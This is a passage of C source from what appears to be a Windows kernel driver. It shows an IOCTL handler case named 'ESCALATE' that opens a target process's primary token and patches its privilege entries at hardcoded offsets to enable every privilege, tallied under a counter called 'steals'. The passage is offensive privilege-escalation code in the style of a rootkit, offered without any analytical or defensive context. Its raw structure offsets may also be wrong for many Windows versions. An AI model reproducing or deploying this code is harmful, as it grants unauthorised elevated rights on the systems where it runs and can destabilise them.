    case YGHV_PROC_OP_ESCALATE: {
        PEPROCESS proc = NULL;
        PVOID tok = NULL;
        NTSTATUS est;
        ULONG i;
        if (r.pid == 0) { st = STATUS_INVALID_PARAMETER; break; }
        est = PsLookupProcessByProcessId((HANDLE)(ULONG_PTR)r.pid, &proc);
        if (!NT_SUCCESS(est)) { st = est; break; }
        tok = PsReferencePrimaryToken(proc);
        if (!tok) { ObDereferenceObject(proc); st = STATUS_UNSUCCESSFUL; break; }
        {
            UCHAR *tokbase = (UCHAR *)tok;
            ULONG privCount = 0, enabled = 0;
            UCHAR *privArray;
            if (!tokbase) { PsDereferencePrimaryToken(tok); ObDereferenceObject(proc); st = STATUS_UNSUCCESSFUL; break; }
            privCount = *(ULONG *)(tokbase + 0x38);
            privArray = tokbase + 0x40;
            if (privCount > 0 && privCount < 128) {
                for (i = 0; i < privCount; i++) {
                    ULONG *attr = (ULONG *)(privArray + i * 16 + 8);
                    *attr |= 0x2;
                    enabled++;
                }
            }
            o[0] = 1; o[1] = enabled; o[2] = privCount; o[3] = 0;
            InterlockedIncrement64(&g_proc_steals);
            st = STATUS_SUCCESS;
        }
        PsDereferencePrimaryToken(tok);
        ObDereferenceObject(proc);
        break;
    }

    default:
        return STATUS_INVALID_PARAMETER;
    }

    if (!NT_SUCCESS(st)) {
        InterlockedIncrement64(&g_proc_fails);
        o[0] = 0;
        *info = YGHV_PROC_HDR_QWORDS * 8;
        return st;
    }

    return STATUS_SUCCESS;
}
